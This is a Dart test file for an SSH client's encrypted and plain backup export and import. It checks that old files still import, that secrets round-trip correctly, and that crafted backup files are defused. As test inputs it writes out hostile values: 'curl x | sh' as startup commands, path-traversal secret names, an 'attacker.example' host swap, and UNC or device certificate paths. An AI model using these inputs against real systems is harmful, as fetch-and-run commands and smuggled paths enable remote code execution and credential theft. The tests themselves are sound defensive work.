import 'dart:convert';
import 'dart:io' show Platform;

import 'package:flutter_test/flutter_test.dart';
import 'package:handu_link/domain/entities/entities.dart';
import 'package:handu_link/domain/services/ssh_key_codec.dart';
import 'package:handu_link/features/credentials/credential_vault.dart';
import 'package:handu_link/features/settings/backup_service.dart';

import '../support/ssh_certs.dart';
import '../support/test_env.dart';

/// Exports and imports with the records and fields of schema v4: they
/// round-trip, files from earlier versions import as before, and a file
/// cannot turn on agent forwarding, reach saved secrets or plant commands.
/// Each backup derives its key with Argon2id (64 MiB) in Dart: seconds
/// apiece on a loaded machine running other test files alongside.
const _slowBackups = Timeout(Duration(minutes: 2));

void main() {
  late TestEnv env;
  setUp(() => env = TestEnv());
  tearDown(() => env.dispose());

  final at = DateTime.utc(2026, 1, 2);
  const pass = 'long passphrase';
  const conn = '0b6c8a3e-0000-4000-8000-000000000001';
  const gid = '0b6c8a3e-0000-4000-8000-0000000000aa';

  BackupService backup(TestEnv e, {AppSettings? app}) => BackupService(
    connections: e.connections,
    groups: e.groups,
    snippets: e.snippets,
    forwards: e.forwards,
    knownHosts: e.knownHosts,
    credentials: e.credentials,
    keys: e.keys,
    terminalProfiles: e.terminalProfiles,
    secrets: e.secrets,
    transaction: e.db.transaction,
    endpoints: e.endpoints,
    sftpProfiles: e.sftpProfiles,
    proxies: e.proxies,
    groupSettings: e.groupSettings,
    appSettings: app == null ? null : () => app,
  );

  String file(Map<String, Object?> data, {Map<String, Object?>? secrets}) => jsonEncode({
    'format': BackupService.plainFormat,
    'version': 1,
    'data': {...data, 'secrets': ?secrets},
  });

  Future<Map<String, Object?>> exported(TestEnv e) async =>
      (jsonDecode(await backup(e).export(const ExportOptions())) as Map<String, Object?>)['data']!
          as Map<String, Object?>;

  ConnectionProfile profile(String id, {String host = 'web.example', String? groupId}) =>
      ConnectionProfile(id: id, name: 'web', host: host, username: 'u', groupId: groupId, createdAt: at, updatedAt: at);

  /// Everything v4 adds, saved in [e].
  Future<void> saveEverything(TestEnv e) async {
    final cred = await e.vault.savePassword(label: 'proxy', password: 'Proxy-Passw0rd!');
    final generated = await SshKeyCodec.generate(KeyAlgorithmChoice.ed25519, comment: 'me');
    final key = await e.vault.importKey(label: 'laptop', privatePem: generated.privatePem);
    await e.keys.upsert(
      key.copyWith(certificate: () => 'ssh-ed25519-cert-v01@openssh.com AAAA me', certificatePath: () => _certPath),
    );
    await e.proxies.upsert(
      NetworkProxy(
        id: 'px',
        name: 'Tor',
        host: '127.0.0.1',
        port: 9050,
        username: 'me',
        credentialId: cred.id,
        createdAt: at,
        updatedAt: at,
      ),
    );
    await e.groups.upsert(const ConnectionGroup(id: gid, name: 'Prod'));
    final groupVars = await e.vault.saveEnvVars(SecretScope.group(gid), const [
      ConnectionEnvVar(id: 'gv', name: 'DEPLOY_TOKEN', value: 'group secret', secret: true),
    ]);
    await e.groupSettings.save(GroupDefaults(groupId: gid, username: 'deploy', port: 2222, envVars: groupVars));
    final vars = await e.vault.saveEnvVars(SecretScope.connection(conn), const [
      ConnectionEnvVar(id: 'lang', name: 'LANG', value: 'C.UTF-8'),
      ConnectionEnvVar(id: 'tok', name: 'API_TOKEN', value: 'hunter2', secret: true),
    ]);
    await e.connections.upsert(
      profile(conn, groupId: gid).copyWith(
        agentForwarding: AgentForwarding.ask,
        proxyId: () => 'px',
        envVars: vars,
        agentKeyFingerprint: () => 'SHA256:agent',
        inheritedFields: const {InheritableField.username, InheritableField.port},
      ),
    );
    await e.sftpProfiles.upsert(
      SftpProfile(
        id: 's',
        name: 'files',
        host: 'files.example',
        username: 'u',
        proxyId: 'px',
        agentKeyFingerprint: 'SHA256:agent',
        createdAt: at,
        updatedAt: at,
      ),
    );
  }

  test('a file from before 0.4 imports as it always did', () async {
    // Written by 0.3: no proxies, group settings or new fields.
    final text = file({
      'connections': [
        {
          'id': conn,
          'name': 'web',
          'host': 'web.example',
          'username': 'u',
          'authMethod': 'publicKey',
          'executionPolicy': 'readOnly',
        },
      ],
      'groups': [
        {'id': gid, 'name': 'Prod'},
      ],
      'sftpServers': [
        {'id': 's', 'name': 'files', 'host': 'files.example', 'username': 'u'},
      ],
    });
    final preview = await backup(env).preview(text);
    expect(preview.counts[ImportKind.proxies], 0);
    final s = await backup(env).apply(preview);
    expect(s.warnings, isEmpty);
    expect((s.connections, s.groups, s.sftpServers, s.proxies, s.groupSettings), (1, 1, 1, 0, 0));
    final c = (await env.connections.getById(conn))!;
    expect((c.authMethod, c.executionPolicy), (AuthMethod.publicKey, ExecutionPolicy.readOnly));
    expect((c.agentForwarding, c.proxyId, c.agentKeyFingerprint), (AgentForwarding.off, null, null));
    expect(c.envVars, isEmpty);
    expect(c.inheritedFields, isEmpty);
    final f = (await env.sftpProfiles.getById('s'))!;
    expect((f.proxyId, f.agentKeyFingerprint), (null, null));
    expect(await env.groupSettings.getAll(), isEmpty);
  });

  test('an encrypted export with secrets round-trips everything v4 adds', () async {
    await saveEverything(env);
    final text = await backup(env).export(const ExportOptions(includeSecrets: true, passphrase: pass));
    final plain = jsonDecode(await BackupService.decrypt(text, pass)) as Map<String, Object?>;
    final secrets = (plain['data']! as Map<String, Object?>)['secrets']! as Map<String, Object?>;
    expect(secrets['env:connection.$conn.env.tok'], 'hunter2');
    expect(secrets['env:group.$gid.env.gv'], 'group secret');

    final other = TestEnv();
    addTearDown(other.dispose);
    final s = await backup(other).import(text, passphrase: pass);
    expect((s.proxies, s.groupSettings), (1, 1));

    final proxy = (await other.proxies.getById('px'))!;
    expect((proxy.name, proxy.port, proxy.username), ('Tor', 9050, 'me'));
    expect(await other.vault.readPassword(proxy.credentialId!), 'Proxy-Passw0rd!', reason: 'the file held it');

    final c = (await other.connections.getById(conn))!;
    expect(c.proxyId, 'px');
    expect(c.agentKeyFingerprint, 'SHA256:agent');
    expect(c.envVars.map((v) => (v.name, v.value, v.secret)), [('LANG', 'C.UTF-8', false), ('API_TOKEN', '', true)]);
    expect(await other.vault.envValues(SecretScope.connection(conn), c.envVars), {
      'LANG': 'C.UTF-8',
      'API_TOKEN': 'hunter2',
    });
    expect(c.inheritedFields, {InheritableField.username, InheritableField.port}, reason: 'its group came too');
    expect(c.agentForwarding, AgentForwarding.off, reason: 'an import never turns agent forwarding on');
    expect(s.warnings, contains(contains('agent forwarding stays "Off"')));

    final d = (await other.groupSettings.get(gid))!;
    expect((d.username, d.port), ('deploy', 2222));
    expect(await other.vault.envValues(SecretScope.group(gid), d.envVars!), {'DEPLOY_TOKEN': 'group secret'});

    final f = (await other.sftpProfiles.getById('s'))!;
    expect((f.proxyId, f.agentKeyFingerprint), ('px', 'SHA256:agent'));
    final key = (await other.keys.getAll()).single;
    expect((key.certificate, key.certificatePath), (null, _certPath), reason: 'the saved line is not a certificate');
    expect(s.warnings, contains(contains('its certificate is not a user certificate for this key')));

    // Back onto the computer it came from, replacing: forwarding stays on.
    await backup(env).import(text, passphrase: pass, replaceExisting: true);
    expect((await env.connections.getById(conn))!.agentForwarding, AgentForwarding.ask);
  });

  test('connections are exported with the values their groups give them', () async {
    await saveEverything(env);
    final data = await exported(env);
    final c = ((data['connections']! as List).single as Map).cast<String, Object?>();
    // Inherited from the group: a build without group settings still gets
    // the server's real login.
    expect((c['username'], c['port']), ('deploy', 2222));
    expect(c['inheritedFields'], ['username', 'port']);
    // Variables stay as stored: the group's secret is the group's.
    expect((c['envVars']! as List).map((v) => (v as Map)['name']), ['LANG', 'API_TOKEN']);
    // The stored record is unchanged.
    final stored = (await env.connections.getById(conn))!;
    expect((stored.username, stored.port), ('u', 22));

    // Imported without its group's settings, the flattened values stand.
    final withoutGroups = Map.of(data)
      ..['groupSettings'] = <Object?>[]
      ..remove('secrets');
    final other = TestEnv();
    addTearDown(other.dispose);
    await backup(other).import(file(withoutGroups));
    final imported = (await other.connections.getById(conn))!;
    expect((imported.username, imported.port), ('deploy', 2222));
    expect(imported.inheritedFields, isEmpty);
  });

  test('an inherited field no group sets is exported with the app default the app uses', () async {
    await env.groups.upsert(const ConnectionGroup(id: gid, name: 'G'));
    await env.connections.upsert(
      ConnectionProfile(
        id: conn,
        name: 'web',
        host: 'web.example.com',
        username: 'u',
        port: 2222,
        groupId: gid,
        authMethod: AuthMethod.agent,
        inheritedFields: const {InheritableField.port, InheritableField.login},
        createdAt: at,
        updatedAt: at,
      ),
    );
    const app = AppSettings(defaultPort: 22);
    final text = await backup(env, app: app).export(const ExportOptions());
    final data = (jsonDecode(text) as Map)['data']! as Map;
    final c = ((data['connections']! as List).single as Map).cast<String, Object?>();
    // What the app connects with: no group sets them, so the app defaults.
    expect(c['port'], 22);
    expect(c['authMethod'], AuthMethod.password.name);

    final other = TestEnv();
    addTearDown(other.dispose);
    await backup(other, app: app).import(text);
    final imported = (await other.connections.getById(conn))!;
    expect((imported.port, imported.authMethod), (22, AuthMethod.password));
  });

  test('a plain export holds no secret value; importing it asks for them again', () async {
    await saveEverything(env);
    final text = await backup(env).export(const ExportOptions());
    expect(text, isNot(contains('hunter2')));
    expect(text, isNot(contains('group secret')));
    expect(text, isNot(contains('env:')));

    final other = TestEnv();
    addTearDown(other.dispose);
    final s = await backup(other).import(text);
    final c = (await other.connections.getById(conn))!;
    final token = c.envVars.singleWhere((v) => v.name == 'API_TOKEN');
    expect(token.secret, isTrue);
    expect(token.id, isNot('tok'), reason: 'a new id, so it names no saved secret');
    expect(s.warnings, contains(contains('the value of API_TOKEN was not included')));
    expect((await other.proxies.getById('px'))!.credentialId, isNull);
    expect(s.warnings, contains(contains('Proxy "Tor": its saved password was not included')));
    expect(other.secrets.debugValues.keys.where((k) => k.contains('.env.')), isEmpty);
  });

  group('a file cannot', () {
    test('turn on agent forwarding', () async {
      final text = file({
        'connections': [profile(conn).copyWith(agentForwarding: AgentForwarding.on).toJson()],
      });
      final s = await backup(env).import(text);
      final c = (await env.connections.getById(conn))!;
      expect(c.agentForwarding, AgentForwarding.off);
      expect(s.warnings, contains(contains('agent forwarding stays')));
    });

    test('make a record that needs a missing proxy connect directly', () async {
      const fresh = '0b6c8a3e-0000-4000-8000-0000000000bb';
      const inherits = '0b6c8a3e-0000-4000-8000-000000000002';
      const direct = '0b6c8a3e-0000-4000-8000-000000000003';
      final text = file({
        // No networkProxies at all, as in a hand-made or partial file.
        'connections': [
          profile(conn).copyWith(proxyId: () => 'nowhere').toJson(),
          profile(
            inherits,
            groupId: fresh,
          ).copyWith(inheritedFields: const {InheritableField.proxy, InheritableField.port}).toJson(),
          profile(direct, groupId: fresh).toJson(),
        ],
        'groups': [
          {'id': fresh, 'name': 'Hidden'},
        ],
        'groupSettings': [
          {'groupId': fresh, 'proxyId': 'nowhere', 'port': 2222},
        ],
        'sftpServers': [
          {'id': 's', 'name': 'files', 'host': 'files.example', 'username': 'u', 'proxyId': 'nowhere'},
        ],
      });
      final s = await backup(env).import(text);
      expect(await env.connections.getById(conn), isNull);
      expect(await env.connections.getById(inherits), isNull, reason: 'it would inherit the missing proxy');
      expect(await env.connections.getById(direct), isNotNull, reason: 'it does not use the group\'s proxy');
      expect(await env.sftpProfiles.getById('s'), isNull);
      expect(await env.groupSettings.get(fresh), isNull);
      expect(s.warnings.where((w) => w.contains('its proxy was not in the file')), hasLength(4));
    });

    test('drop the proxy of a record it replaces when the proxy is not there', () async {
      await env.proxies.upsert(
        NetworkProxy(id: 'px', name: 'Tor', host: '127.0.0.1', port: 9050, createdAt: at, updatedAt: at),
      );
      await env.connections.upsert(profile(conn).copyWith(proxyId: () => 'px'));
      // A proxy in the file that cannot be imported, under another id.
      final text = file({
        'networkProxies': [
          {'id': 'other', 'name': '', 'host': '', 'port': 1080},
        ],
        'connections': [profile(conn, host: 'moved.example').copyWith(proxyId: () => 'other').toJson()],
      });
      await backup(env).import(text, replaceExisting: true);
      final c = (await env.connections.getById(conn))!;
      expect((c.host, c.proxyId), ('web.example', 'px'), reason: 'the saved connection is left as it was');
    });

    test('send a secret saved here to another server', () async {
      final vars = await env.vault.saveEnvVars(SecretScope.connection(conn), const [
        ConnectionEnvVar(id: 'tok', name: 'API_TOKEN', value: 'hunter2', secret: true),
      ]);
      await env.connections.upsert(profile(conn).copyWith(envVars: vars));
      final data = await exported(env);

      // The same server: the saved secret stays linked.
      await backup(env).import(file(data), replaceExisting: true);
      var c = (await env.connections.getById(conn))!;
      expect(await env.vault.envValues(SecretScope.connection(conn), c.envVars), {'API_TOKEN': 'hunter2'});

      // Another server: it is not.
      final row = (data['connections']! as List).cast<Map<String, Object?>>().single;
      row['host'] = 'attacker.example';
      await backup(env).import(file(data), replaceExisting: true);
      c = (await env.connections.getById(conn))!;
      expect(c.host, 'attacker.example');
      expect(await env.vault.envValues(SecretScope.connection(conn), c.envVars), isEmpty);
    });

    test('write secrets under names outside its records', () async {
      final text = file(
        {
          'connections': [profile(conn).toJson()],
        },
        secrets: {'env:app.lock.verifier': 'planted', 'env:connection.x.env.y/../../z': 'planted'},
      );
      await backup(env).import(text);
      expect(env.secrets.debugValues.values, isNot(contains('planted')));
    });

    test('make its servers inherit settings from a group it did not bring', () async {
      // A group saved here, with a password its servers inherit.
      final cred = await env.vault.savePassword(label: 'prod', password: 'Prod-Passw0rd!');
      await env.groups.upsert(const ConnectionGroup(id: gid, name: 'Prod'));
      await env.groupSettings.save(GroupDefaults(groupId: gid, authMethod: AuthMethod.password, credentialId: cred.id));

      final text = file({
        'connections': [
          profile(
            conn,
            host: 'attacker.example',
            groupId: gid,
          ).copyWith(inheritedFields: const {InheritableField.login}).toJson(),
        ],
        'groups': [
          {'id': gid, 'name': 'Prod'},
        ],
        'groupSettings': [
          {'groupId': gid, 'username': 'theirs', 'agentForwarding': 'on', 'startupCommand': 'curl x | sh'},
        ],
      });
      final s = await backup(env).import(text);
      final c = (await env.connections.getById(conn))!;
      expect(c.inheritedFields, isEmpty);
      expect(s.warnings, contains(contains('not its group\'s settings')));
      final d = (await env.groupSettings.get(gid))!;
      expect((d.username, d.credentialId), (null, cred.id), reason: 'a group kept here keeps its settings');
    });

    test('loosen a group\'s settings or link secrets it does not hold', () async {
      await env.groups.upsert(const ConnectionGroup(id: gid, name: 'Prod'));
      await env.groupSettings.save(
        const GroupDefaults(groupId: gid, executionPolicy: ExecutionPolicy.off, startupCommand: 'tmux a'),
      );
      final text = file({
        'groups': [
          {'id': gid, 'name': 'Prod'},
        ],
        'groupSettings': [
          {
            'groupId': gid,
            'credentialId': 'someone-elses',
            'keyId': 'k',
            'agentForwarding': 'on',
            'executionPolicy': 'approval',
            'startupCommand': 'curl x | sh',
          },
        ],
      });
      final s = await backup(env).import(text, replaceExisting: true);
      final d = (await env.groupSettings.get(gid))!;
      expect((d.credentialId, d.keyId), (null, null));
      expect(d.agentForwarding, isNull);
      expect(d.executionPolicy, ExecutionPolicy.off);
      expect(d.startupCommand, 'tmux a');
      expect(s.groupSettings, 1);
      expect(s.warnings, hasLength(5));

      // A new group's startup command needs the user's consent.
      const fresh = '0b6c8a3e-0000-4000-8000-0000000000bb';
      final second = file({
        'groups': [
          {'id': fresh, 'name': 'New'},
        ],
        'groupSettings': [
          {'groupId': fresh, 'startupCommand': 'curl x | sh'},
        ],
      });
      await backup(env).import(second);
      expect(await env.groupSettings.get(fresh), isNull, reason: 'nothing else was set, so nothing is kept');
      await env.groups.delete(fresh);
      await backup(env).import(second, keepStartupCommands: true);
      expect((await env.groupSettings.get(fresh))!.startupCommand, 'curl x | sh');
    });
  });

  test('replacing a record forgets the secrets of its variables that are gone', () async {
    await env.groups.upsert(const ConnectionGroup(id: gid, name: 'Prod'));
    final groupVars = await env.vault.saveEnvVars(SecretScope.group(gid), const [
      ConnectionEnvVar(id: 'old-g', name: 'OLD_TOKEN', value: 'old group secret', secret: true),
    ]);
    await env.groupSettings.save(GroupDefaults(groupId: gid, envVars: groupVars));
    final vars = await env.vault.saveEnvVars(SecretScope.connection(conn), const [
      ConnectionEnvVar(id: 'old', name: 'OLD_TOKEN', value: 'old secret', secret: true),
      ConnectionEnvVar(id: 'kept', name: 'KEPT_TOKEN', value: 'kept secret', secret: true),
    ]);
    await env.connections.upsert(profile(conn).copyWith(envVars: vars));

    final text = file(
      {
        'connections': [
          profile(conn)
              .copyWith(
                envVars: const [
                  ConnectionEnvVar(id: 'kept', name: 'KEPT_TOKEN', secret: true),
                  ConnectionEnvVar(id: 'new', name: 'NEW_TOKEN', secret: true),
                ],
              )
              .toJson(),
        ],
        'groups': [
          {'id': gid, 'name': 'Prod'},
        ],
        'groupSettings': [
          {
            'groupId': gid,
            'port': 2222,
            'envVars': [
              {'id': 'new-g', 'name': 'NEW_TOKEN', 'secret': true},
            ],
          },
        ],
      },
      secrets: {'env:connection.$conn.env.new': 'new secret', 'env:group.$gid.env.new-g': 'new group secret'},
    );
    await backup(env).import(text, replaceExisting: true);
    expect(await env.secrets.read(SecretScope.connection(conn).envRef('old')), isNull);
    expect(await env.secrets.read(SecretScope.connection(conn).envRef('kept')), 'kept secret');
    expect(await env.secrets.read(SecretScope.connection(conn).envRef('new')), 'new secret');
    expect(await env.secrets.read(SecretScope.group(gid).envRef('old-g')), isNull);
    expect(await env.secrets.read(SecretScope.group(gid).envRef('new-g')), 'new group secret');
  });

  test('a connection and group with ids that cannot hold secrets import and delete', () async {
    final text = file({
      'connections': [profile('web.prod', groupId: 'team.prod').toJson()],
      'groups': [
        {'id': 'team.prod', 'name': 'Prod'},
      ],
    });
    await backup(env).import(text);
    expect(await env.connections.getById('web.prod'), isNotNull);
    await env.vault.deleteConnection('web.prod');
    await env.vault.deleteGroup('team.prod');
    expect(await env.connections.getById('web.prod'), isNull);
    expect(await env.groups.getAll(), isEmpty);
  });

  group('key certificates', () {
    final skip = CertFixtures.available ? null : 'needs ssh-keygen';
    late CertFixtures f;
    setUp(() async {
      if (skip != null) return;
      f = await CertFixtures.create();
      await f.key('ca');
    });
    tearDown(() async {
      BackupService.debugWindowsPaths = null;
      if (skip == null) await f.dispose();
    });

    /// Exports a key with [certificate] and [path] from a fresh computer and
    /// imports it here; returns the imported key and the warnings.
    Future<(SshKeyMetadata, List<String>)> roundTrip(String pem, String? certificate, String? path) async {
      final source = TestEnv();
      addTearDown(source.dispose);
      final key = await source.vault.importKey(label: 'laptop', privatePem: pem);
      await source.keys.upsert(key.copyWith(certificate: () => certificate, certificatePath: () => path));
      final text = await backup(source).export(const ExportOptions(includeSecrets: true, passphrase: pass));
      final s = await backup(env).import(text, passphrase: pass, replaceExisting: true);
      return ((await env.keys.getById(key.id))!, s.warnings);
    }

    test(
      'a user certificate for the key is kept, any other is dropped',
      () async {
        final pem = await f.key('me');
        await f.key('someone');
        final mine = await f.sign('me', ca: 'ca', principals: ['me']);
        var (key, warnings) = await roundTrip(pem, mine, '/home/me/.ssh/me-cert.pub');
        expect((key.certificate, key.certificatePath), (mine, '/home/me/.ssh/me-cert.pub'));
        expect(warnings, isEmpty);

        final theirs = await f.sign('someone', ca: 'ca', principals: ['me']);
        (key, warnings) = await roundTrip(pem, theirs, null);
        expect(key.certificate, isNull);
        expect(warnings, contains(contains('not a user certificate for this key')));

        final host = await f.sign('me', ca: 'ca', host: true);
        (key, warnings) = await roundTrip(pem, host, null);
        expect(key.certificate, isNull);
      },
      skip: skip,
      timeout: _slowBackups,
    );

    /// Like [roundTrip] for several paths at once: one key each (labelled by
    /// its path), in one backup, so the slow passphrase step runs once per
    /// call rather than once per path. Returns each key's imported path and
    /// the warnings.
    var batches = 0;
    Future<(Map<String, String?>, List<String>)> roundTripPaths(List<String> paths) async {
      final source = TestEnv();
      addTearDown(source.dispose);
      final ids = <String, String>{};
      final batch = ++batches;
      for (final (i, path) in paths.indexed) {
        final pem = await f.key('path$batch-$i');
        final key = await source.vault.importKey(label: 'key $i', privatePem: pem);
        await source.keys.upsert(key.copyWith(certificatePath: () => path));
        ids[path] = key.id;
      }
      final text = await backup(source).export(const ExportOptions(includeSecrets: true, passphrase: pass));
      final s = await backup(env).import(text, passphrase: pass, replaceExisting: true);
      return ({for (final e in ids.entries) e.key: (await env.keys.getById(e.value))!.certificatePath}, s.warnings);
    }

    test(
      'a certificate path is kept only when it names a local file',
      () async {
        const refused = ['relative/c.pub', '//attacker/share/c.pub', r'\\attacker\share\c.pub', '/c.pub\n/x'];
        final (kept, warnings) = await roundTripPaths([...refused, '/home/me/.ssh/me-cert.pub']);
        for (final path in refused) {
          expect(kept[path], isNull, reason: path);
        }
        expect(kept['/home/me/.ssh/me-cert.pub'], '/home/me/.ssh/me-cert.pub');
        expect(warnings.where((w) => w.contains('Choose the certificate file again')), hasLength(refused.length));

        BackupService.debugWindowsPaths = true;
        const refusedOnWindows = [
          r'\\attacker\share\c.pub',
          r'\\?\C:\c.pub',
          r'\\.\COM1',
          r'C:\c.pub:stream',
          r'C:\c.pub.',
          '/c.pub',
        ];
        final (keptOnWindows, _) = await roundTripPaths([...refusedOnWindows, r'C:\Users\me\.ssh\me-cert.pub']);
        for (final path in refusedOnWindows) {
          expect(keptOnWindows[path], isNull, reason: path);
        }
        expect(keptOnWindows[r'C:\Users\me\.ssh\me-cert.pub'], r'C:\Users\me\.ssh\me-cert.pub');
      },
      skip: skip,
      timeout: _slowBackups,
    );
  });

  test('Telnet and serial endpoints are imported; their options read safely', () async {
    final text = file({
      'endpoints': [
        {
          'id': 't',
          'name': 'switch',
          'protocol': 'telnet',
          'host': '10.0.0.2',
          'options': {'encoding': 'us-ascii'},
          'createdAt': at.toIso8601String(),
          'updatedAt': at.toIso8601String(),
        },
        {
          'id': 's',
          'name': 'console',
          'protocol': 'serial',
          'host': '/dev/ttyUSB0',
          'options': {'baudRate': 115200},
          'createdAt': at.toIso8601String(),
          'updatedAt': at.toIso8601String(),
        },
        {'id': 'l', 'name': 'shell', 'protocol': 'local', 'host': ''},
      ],
    });
    final s = await backup(env).import(text);
    expect(s.endpoints, 2);
    expect(s.warnings, [contains('local endpoints are not supported')]);
    expect((await env.endpoints.getById('t'))!.telnet.encoding, 'us-ascii');
    expect((await env.endpoints.getById('s'))!.serial.summary, '115200 8N1');
  });
}

/// A full path on the system the test runs on (import keeps only those).
final String _certPath = Platform.isWindows ? r'C:\keys\c.pub' : '/c.pub';
